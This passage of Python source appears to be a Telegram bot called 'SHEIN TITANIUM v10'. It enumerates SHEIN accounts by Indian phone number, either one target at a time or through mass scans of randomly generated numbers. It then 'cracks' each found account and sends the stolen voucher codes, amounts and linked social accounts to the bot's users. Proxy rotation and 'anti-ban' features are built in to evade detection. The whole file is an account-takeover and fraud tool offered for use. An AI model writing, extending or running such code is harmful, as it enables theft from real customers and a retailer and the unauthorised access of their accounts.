        f"• 919876543210\n"
        f"• 09876543210\n"
        f"• 00919876543210\n\n"
        f"💡 **Tip:** Any Indian number starting with 6,7,8,9\n\n"
        f"Enter phone number now:{FOOTER}",
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("⬅️ BACK", callback_data="back_to_main")]
        ])
    )

@app.on_callback_query(filters.regex("back_to_main"))
async def back_to_main(client, callback):
    user_id = callback.from_user.id
    
    # Check join status first
    if not await require_join_check(client, user_id, callback.message.chat.id,
                                  callback_query=callback):
        return
    
    # Clear state
    if user_id in user_states:
        del user_states[user_id]
    
    user_stats = engine.get_user_stats(user_id)
    
    await callback.message.edit_text(
        f"💎 **SHEIN TITANIUM v10 (GOD MODE)**\n\n"
        f"👤 **User:** {callback.from_user.first_name}\n"
        f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
        f"📊 **Your Stats:**\n"
        f"• Scanned: `{user_stats['total_scans']:,}`\n"
        f"• Hits: `{user_stats['total_hits']:,}`\n\n"
        f"Choose an option:",
        reply_markup=main_kb()
    )

@app.on_message(filters.text & filters.private)
async def handle_text(client, message):
    user_id = message.from_user.id
    
    # Check join status for all text messages
    if not await require_join_check(client, user_id, message.chat.id):
        return
    
    # Handle target attack
    if user_id in user_states and user_states[user_id] == "waiting_for_phone":
        raw_phone = message.text.strip()
        
        # Normalize phone number
        phone = normalize_indian_phone(raw_phone)
        
        if not phone:
            await message.reply_text(
                f"❌ **Invalid Indian Phone Number!**\n\n"
                f"📱 You entered: `{raw_phone}`\n\n"
                f"✅ **Valid Examples:**\n"
                f"• 9876543210\n"
                f"• +919876543210\n"
                f"• 919876543210\n"
                f"• 09876543210\n\n"
                f"🔢 **Rules:**\n"
                f"• Must be Indian number\n"
                f"• Must start with 6,7,8,9\n"
                f"• 10 digits after normalization\n\n"
                f"Please send valid number:"
            )
            return
        
        # Clear state
        del user_states[user_id]
        
        # Start checking
        processing_msg = await message.reply_text(
            f"🎯 **Targeting:** `{phone}`\n"
            f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
            f"⏳ **Status:** Checking account...\n"
            f"🔍 **Process:**\n"
            f"1️⃣ Validating number ✓\n"
            f"2️⃣ Rotating proxy...\n"
            f"3️⃣ Checking SHEIN database...\n"
            f"⏰ **ETA:** 10-20 seconds"
        )
        
        # Run in thread to avoid blocking
        loop = asyncio.get_event_loop()
        try:
            result = await loop.run_in_executor(
                engine.executor, 
                engine.check_single_target_sync, 
                phone,
                user_id
            )
            
            await processing_msg.edit_text(
                result,
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🎯 ANOTHER TARGET", callback_data="target"),
                     InlineKeyboardButton("⚡ MASS SCAN", callback_data="mass_scan")],
                    [InlineKeyboardButton("🏠 MAIN MENU", callback_data="back_to_main")]
                ])
            )
        except Exception as e:
            await processing_msg.edit_text(
                f"❌ **Error Processing Request**\n\n"
                f"📱 Phone: `{raw_phone}`\n"
                f"⚠️ Error: {str(e)[:200]}\n\n"
                f"💡 Please try again or use a different number",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔄 TRY AGAIN", callback_data="target")]
                ])
            )

@app.on_callback_query(filters.regex("mass_scan"))
async def cb_mass_scan(client, callback):
    user_id = callback.from_user.id
    
    # Check join status
    if not await require_join_check(client, user_id, callback.message.chat.id,
                                  callback_query=callback):
        return
    
    # Check if already scanning for this user
    user_stats = engine.get_user_stats(user_id)
    if user_stats.get("is_scanning", False):
        return await callback.answer("You are already scanning! Check your previous message.", show_alert=True)
    
    await callback.answer("🚀 Starting 1000x Mass Scan...", show_alert=False)
    
    # Start mass scan for this user
    engine.set_user_scanning(user_id, True)
    engine.update_user_stats(user_id)  # Initialize if not exists
    
    start_msg = await callback.message.edit_text(
        f"🚀 **1000x MASS SCAN STARTED**\n\n"
        f"👤 **User:** {callback.from_user.first_name}\n"
        f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
        f"📊 **Initializing...**\n"
        f"• Generating 1000 random numbers\n"
        f"• Preparing proxy rotation\n"
        f"• Setting up anti-ban system\n\n"
        f"⏳ **Status:** Please wait...",
        reply_markup=scan_stop_kb()
    )
    
    # Start scan in background
    asyncio.create_task(mass_scan_loop(user_id, start_msg))

@app.on_callback_query(filters.regex("stats"))
async def cb_stats(client, callback):
    user_id = callback.from_user.id
    
    # Check join status
    if not await require_join_check(client, user_id, callback.message.chat.id,
                                  callback_query=callback):
        return
    
    user_stats = engine.get_user_stats(user_id)
    proxy_stats = engine.get_proxy_stats()
    total_users = len(engine.user_scanning)
    active_users = len([u for u in engine.user_scanning.values() if u.get("is_scanning", False)])
    
    proxy_usage = (proxy_stats['proxy_requests'] / proxy_stats['total_requests'] * 100) if proxy_stats['total_requests'] > 0 else 0
    
    stats_text = f"""
📊 **YOUR SCANNING STATISTICS**

👤 **User:** {callback.from_user.first_name}
🔢 **Your Numbers Scanned:** `{user_stats['total_scans']:,}`
🎯 **Your Accounts Found:** `{user_stats['total_hits']:,}`
⚡ **Your Success Rate:** `{(user_stats['total_hits']/user_stats['total_scans']*100 if user_stats['total_scans'] > 0 else 0):.2f}%`

📈 **YOUR CURRENT STATUS:**
• Scanning: {'✅ ACTIVE' if user_stats['is_scanning'] else '❌ INACTIVE'}
• Batches Completed: `{user_stats.get('batch_count', 0)}`
• Batch Size: `{BATCH_SIZE}` numbers

🌐 **PROXY SYSTEM:**
• Proxy Mode: {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}
• Total Proxies: `{len(PROXY_LIST) if PROXY_ENABLED else 0}`
• Proxy Usage: `{proxy_usage:.1f}%`
• Total Requests: `{proxy_stats['total_requests']:,}`
• Proxy Requests: `{proxy_stats['proxy_requests']:,}`

👥 **SYSTEM WIDE:**
• Total Users: `{total_users}`
• Active Scanners: `{active_users}`
• Thread Pool: `50 workers`

💎 **PERFORMANCE:**
• Speed: ~1000 req/sec
• Anti-Ban: ✅ ACTIVE
• Stealth Mode: ✅ ENABLED
• Proxy Rotation: ✅ ENABLED{FOOTER}
"""
    
    await callback.message.edit_text(
        stats_text,
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("🔄 REFRESH", callback_data="stats"),
             InlineKeyboardButton("⚡ START SCAN", callback_data="mass_scan")],
            [InlineKeyboardButton("🔧 PROXY INFO", callback_data="proxy_info"),
             InlineKeyboardButton("🏠 MAIN MENU", callback_data="back_to_main")]
        ])
    )

@app.on_callback_query(filters.regex("stop"))
async def cb_stop(client, callback):
    user_id = callback.from_user.id
    
    # Stop scanning for this user
    engine.set_user_scanning(user_id, False)
    
    user_stats = engine.get_user_stats(user_id)
    
    await callback.answer("⏹️ Stopping your scan...", show_alert=False)
    
    await callback.message.edit_text(
        f"🛑 **YOUR SCAN STOPPED**\n\n"
        f"👤 **User:** {callback.from_user.first_name}\n"
        f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
        f"📊 **Your Final Stats:**\n"
        f"• Total Scanned: `{user_stats['total_scans']:,}`\n"
        f"• Total Hits: `{user_stats['total_hits']:,}`\n"
        f"• Batches Completed: `{user_stats.get('batch_count', 0)}`\n"
        f"• Success Rate: `{(user_stats['total_hits']/user_stats['total_scans']*100 if user_stats['total_scans'] > 0 else 0):.2f}%`\n\n"
        f"Choose next action:",
        reply_markup=main_kb()
    )

@app.on_callback_query(filters.regex("dummy"))
async def dummy_cb(client, callback):
    """Handle dummy button clicks"""
    await callback.answer("ℹ️ This shows your current join status", show_alert=False)

async def mass_scan_loop(user_id, status_msg):
    """Main loop for mass scanning for specific user"""
    
    # Check join status before starting loop
    all_joined, not_joined, joined = await check_joined_with_cache(app, user_id, force_check=True)
    if not all_joined:
        engine.set_user_scanning(user_id, False)
        await status_msg.edit_text(
            f"❌ **SCAN STOPPED**\n\n"
            f"👤 **User:** {status_msg.chat.first_name}\n"
            f"🚫 **Reason:** You left some channels!\n"
            f"✅ **Joined:** {len(joined)}/{len(FORCE_JOIN_CHANNELS)}\n"
            f"❌ **Missing:** {len(not_joined)}\n\n"
            f"Rejoin all channels and try again:",
            reply_markup=join_keyboard(not_joined, joined)
        )
        return
    
    # High concurrency connector
    connector = aiohttp.TCPConnector(limit=10, ssl=False, ttl_dns_cache=300)
    
    try:
        async with aiohttp.ClientSession(connector=connector) as session:
            batch_count = 0
            
            while True:
                # Check if user wants to stop
                user_stats = engine.get_user_stats(user_id)
                if not user_stats.get("is_scanning", False):
                    break
                
                # Check join status before each batch
                all_joined, not_joined, joined = await check_joined_with_cache(app, user_id)
                if not all_joined:
                    engine.set_user_scanning(user_id, False)
                    await status_msg.edit_text(
                        f"❌ **SCAN STOPPED**\n\n"
                        f"👤 **User:** {status_msg.chat.first_name}\n"
                        f"🚫 **Reason:** You left some channels!\n"
                        f"✅ **Joined:** {len(joined)}/{len(FORCE_JOIN_CHANNELS)}\n"
                        f"❌ **Missing:** {len(not_joined)}\n\n"
                        f"Rejoin all channels and try again:",
                        reply_markup=join_keyboard(not_joined, joined)
                    )
                    break
                
                batch_count += 1
                engine.increment_batch_count(user_id)
                
                # Update status
                try:
                    await status_msg.edit_text(
                        f"🚀 **1000x MASS SCAN - BATCH #{batch_count}**\n\n"
                        f"👤 **User:** {status_msg.chat.first_name}\n"
                        f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
                        f"📊 **Your Progress:**\n"
                        f"• Your Total Scanned: `{user_stats['total_scans']:,}`\n"
                        f"• Your Total Hits: `{user_stats['total_hits']:,}`\n"
                        f"• Current Batch: `{BATCH_SIZE}` numbers\n\n"
                        f"⏳ **Status:** Generating numbers with proxy rotation...",
                        reply_markup=scan_stop_kb()
                    )
                except:
                    pass
                
                # Get fresh token
                guest_token = await asyncio.get_event_loop().run_in_executor(
                    engine.executor, 
                    engine.get_guest_token
                )
                
                if not guest_token:
                    print(f"[⚠️] Token failed for user {user_id}")
                    await asyncio.sleep(5)
                    continue
                
                # Scan batch
                try:
                    numbers, hits = await engine.mass_scan_batch(session, guest_token, user_id)
                    engine.update_user_stats(user_id, scans=len(numbers), hits=len(hits))
                    
                    # Update status after scan
                    user_stats = engine.get_user_stats(user_id)
                    try:
                        await status_msg.edit_text(
                            f"✅ **BATCH #{batch_count} COMPLETE**\n\n"
                            f"👤 **User:** {status_msg.chat.first_name}\n"
                            f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
                            f"📊 **Batch Results:**\n"
                            f"• Numbers Checked: `{len(numbers)}`\n"
                            f"• Accounts Found: `{len(hits)}`\n"
                            f"• Success Rate: `{(len(hits)/len(numbers)*100):.1f}%`\n\n"
                            f"📈 **Your Overall:**\n"
                            f"• Total Scanned: `{user_stats['total_scans']:,}`\n"
                            f"• Total Hits: `{user_stats['total_hits']:,}`\n\n"
                            f"⚡ **Cracking accounts with proxy...**",
                            reply_markup=scan_stop_kb()
                        )
                    except:
                        pass
                    
                    # Process hits
                    if hits:
                        # Send batch summary
                        summary_msg = await app.send_message(
                            status_msg.chat.id,
                            f"🎯 **YOUR BATCH #{batch_count} RESULTS**\n\n"
                            f"👤 User: {status_msg.chat.first_name}\n"
                            f"🌐 Proxy Mode: {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
                            f"🔢 Numbers Checked: `{len(numbers)}`\n"
                            f"🎯 Accounts Found: `{len(hits)}`\n"
                            f"⚡ Success Rate: `{(len(hits)/len(numbers)*100):.1f}%`\n\n"
                            f"🔓 **Cracking {len(hits)} accounts with proxy rotation...**"
                        )
                        
                        # Crack each hit
                        successful_cracks = 0
                        total_vouchers = 0
                        
                        for phone, enc_id in hits:
                            try:
                                data = await asyncio.get_event_loop().run_in_executor(
                                    engine.executor,
                                    engine.crack_scan_hit,
                                    phone,
                                    enc_id
                                )
                                
                                if data:
                                    successful_cracks += 1
                                    total_vouchers += len(data['coupons'])
                                    
                                    # Format result
                                    result_text = f"""
🚨 **ACCOUNT CRACKED!** 🚨

👤 **User:** {status_msg.chat.first_name}
📱 **Phone:** `{phone}`
🆔 **ID:** `{enc_id[:15]}...`
🔗 **Socials:** {data['socials']}
🌐 **Proxy Used:** {'✅ YES' if PROXY_ENABLED else '❌ NO'}

💰 **VOUCHERS ({len(data['coupons'])}):**
"""
                                    # Add first 5 coupons
                                    for coupon in data['coupons'][:5]:
                                        result_text += f"• `{coupon['code']}` - ₹{coupon['amt']}\n"
                                    
                                    if len(data['coupons']) > 5:
                                        result_text += f"... and {len(data['coupons']) - 5} more\n"
                                    
                                    # Send to user
                                    try:
                                        await app.send_message(
                                            status_msg.chat.id,
                                            result_text,
                                            disable_web_page_preview=True
                                        )
                                    except:
                                        pass
                                    
                                    # Small delay between sends
                                    await asyncio.sleep(0.3)
                                    
                            except Exception as e:
                                print(f"Crack error for user {user_id}: {e}")
                                continue
                        
                        # Update summary
                        try:
                            await summary_msg.edit_text(
                                f"✅ **YOUR BATCH #{batch_count} COMPLETE**\n\n"
                                f"👤 User: {status_msg.chat.first_name}\n"
                                f"🌐 Proxy Mode: {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
                                f"🔢 Numbers Checked: `{len(numbers)}`\n"
                                f"🎯 Accounts Found: `{len(hits)}`\n"
                                f"🔓 Successfully Cracked: `{successful_cracks}`\n"
                                f"💰 Vouchers Extracted: `{total_vouchers}`\n\n"
                                f"⚡ **Ready for next batch with proxy rotation!**"
                            )
                        except:
                            pass
                    
                    # Update UI for next batch
                    user_stats = engine.get_user_stats(user_id)
                    try:
                        await status_msg.edit_text(
                            f"🚀 **READY FOR BATCH #{batch_count + 1}**\n\n"
                            f"👤 **User:** {status_msg.chat.first_name}\n"
                            f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
                            f"📊 **Your Overall Progress:**\n"
                            f"• Total Scanned: `{user_stats['total_scans']:,}`\n"
                            f"• Total Hits: `{user_stats['total_hits']:,}`\n"
                            f"• Success Rate: `{(user_stats['total_hits']/user_stats['total_scans']*100 if user_stats['total_scans'] > 0 else 0):.1f}%`\n\n"
                            f"⏳ **Next batch in:** 5 seconds",
                            reply_markup=scan_stop_kb()
                        )
                    except:
                        pass
                    
                    # Delay between batches
                    await asyncio.sleep(5)
                    
                except Exception as e:
                    print(f"Batch error for user {user_id}: {e}")
                    await asyncio.sleep(5)
                    continue
                
    except Exception as e:
        print(f"Mass scan loop error for user {user_id}: {e}")
    
    finally:
        # Cleanup
        engine.set_user_scanning(user_id, False)
        
        user_stats = engine.get_user_stats(user_id)
        try:
            await status_msg.edit_text(
                f"✅ **YOUR SCAN SESSION ENDED**\n\n"
                f"👤 **User:** {status_msg.chat.first_name}\n"
                f"🌐 **Proxy Mode:** {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}\n"
                f"📊 **Your Final Results:**\n"
                f"• Total Batches: `{batch_count}`\n"
                f"• Total Scanned: `{user_stats['total_scans']:,}`\n"
                f"• Total Hits: `{user_stats['total_hits']:,}`\n"
                f"• Success Rate: `{(user_stats['total_hits']/user_stats['total_scans']*100 if user_stats['total_scans'] > 0 else 0):.2f}%`\n\n"
                f"Choose next action:",
                reply_markup=main_kb()
            )
        except:
            pass

if __name__ == "__main__":
    print("=" * 60)
    print("🚀 SHEIN TITANIUM v10 BOT STARTING...")
    print(f"⚡ Mode: Multi-User Target + 1000x Mass Scan")
    print(f"📱 Phone Support: All Indian Formats")
    print(f"👥 Multi-User: Unlimited Users")
    print(f"🔐 Force Join: Strict Enforcement")
    print(f"🔢 Batch Size: {BATCH_SIZE} numbers")
    print(f"🌐 Proxy Mode: {'✅ ACTIVE' if PROXY_ENABLED else '❌ DISABLED'}")
    if PROXY_ENABLED:
        print(f"🔧 Loaded Proxies: {len(PROXY_LIST)}")
    print("=" * 60)
    
    app.run()